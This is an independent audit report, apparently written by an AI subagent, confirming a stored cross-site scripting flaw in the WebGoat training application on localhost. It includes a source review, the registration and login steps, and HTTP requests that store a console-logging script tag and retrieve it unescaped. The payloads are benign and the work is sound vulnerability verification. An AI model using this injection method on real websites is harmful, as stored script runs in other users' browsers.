# H3 Independent Audit — Stored XSS (CrossSiteScriptingStored)

**Hypothesis:** Stored XSS lesson stores user-submitted comment/content and later serves it without adequate encoding, so a stored payload executes for subsequent viewers.

**Auditor method:** Independent subagent — designed own registration, own unique marker payload, own success criteria. Did not read verifier evidence (`H3.md`).

**Target:** `http://localhost:8280/WebGoat`  
**Class:** `xss-stored`  
**Location:** `lessons/xss/stored` (`/CrossSiteScriptingStored/stored-xss`)

---

## 1. Source review (StoredXssComments.java only)

File: `targets/webgoat/src/main/java/org/owasp/webgoat/lessons/xss/stored/StoredXssComments.java`

Findings from independent read:

- `POST /CrossSiteScriptingStored/stored-xss` parses the JSON body into a `Comment`, sets username/timestamp, and appends it to an in-memory `userComments` map **with no sanitization or HTML encoding** of `comment.getText()`.
- `GET /CrossSiteScriptingStored/stored-xss` returns the combined list (seed + user comments) as `application/json` with the text field as stored — again with no encoding.
- Seed data itself includes a raw `<script>console.warn('unit test me')</script>...` string, confirming the lesson intentionally re-serves executable markup.
- Success grading only checks for substring `<script>webgoat.customjs.phoneHome()</script>`; it does not filter arbitrary script.

## 2. Live reproduction

### Auth

- Registered unique user: `audith32494` / password length 8 (WebGoat requires 6–10 chars).
- Registration: `POST /WebGoat/register.mvc` → `302` to `/WebGoat/attack?username=audith32494`
- Login: `POST /WebGoat/login` → `302` to `/WebGoat/welcome.mvc`
- Session cookie: `JSESSIONID=0EF7994F2500C95A014F786072C5BD42`
- Confirmed authenticated via `GET /WebGoat/start.mvc` (page contained username `audith32494` and Logout).

### Unique marker payload (auditor-chosen, not shared with verifier)

```
MARKER = AUDITH3_1785712494_89687
text   = <script>console.log('AUDITH3_1785712494_89687')</script>
```

### POST store

```http
POST /WebGoat/CrossSiteScriptingStored/stored-xss
Content-Type: application/json
Cookie: JSESSIONID=0EF7994F2500C95A014F786072C5BD42

{"text": "<script>console.log('AUDITH3_1785712494_89687')</script>"}
```

**Response:** HTTP 200, `Content-Type: application/json`

```json
{
  "lessonCompleted" : false,
  "feedback" : "We cannot see the payload in your submission, but XSS can be tricky. ...",
  "assignment" : "StoredXssComments",
  "attemptWasMade" : true
}
```

(Lesson incomplete because success criteria look for `phoneHome()` specifically; that is orthogonal to whether arbitrary script is stored.)

### GET retrieve

```http
GET /WebGoat/CrossSiteScriptingStored/stored-xss
Accept: application/json
Cookie: JSESSIONID=0EF7994F2500C95A014F786072C5BD42
```

**Response:** HTTP 200 — first comment is the auditor's payload, **verbatim and unescaped**:

```json
[ {
  "user" : "audith32494",
  "dateTime" : "2026-08-03, 01:14:54",
  "text" : "<script>console.log('AUDITH3_1785712494_89687')</script>"
}, {
  "user" : "guest",
  ...
}, {
  "user" : "secUriTy",
  "text" : "<script>console.warn('unit test me')</script>Comment for Unit Testing"
} ]
```

### Success criteria check (auditor-defined)

| Criterion | Result |
|-----------|--------|
| Unique marker present in GET body | **YES** (`AUDITH3_1785712494_89687`) |
| Raw `<script>` tag returned (not HTML-entity encoded) | **YES** (`raw_script_unescaped: True`, no `&lt;script`) |
| Server applied encoding/sanitization on store or serve | **NO** |
| Payload attributable to auditor's session user | **YES** (`user: audith32494`) |

## 3. Verdict

**audited-confirmed**

The stored-XSS claim holds under independent test:

1. Server accepts arbitrary HTML/JS in comment text.
2. Server persists it without encoding.
3. Server re-serves the exact script string to subsequent GETs for that user (and seed data already demonstrates script re-serving).

Any client that inserts `comment.text` into the DOM via a sink such as `innerHTML` will execute the stored payload — which is the stored-XSS vulnerability class. The JSON API response alone already proves storage + re-serve without adequate encoding.

## 4. What was not used

- Did not open `evidence/H3.md` (verifier evidence).
- Did not read lesson adoc/hints/solutions.
- Did not touch `ledger.json`.
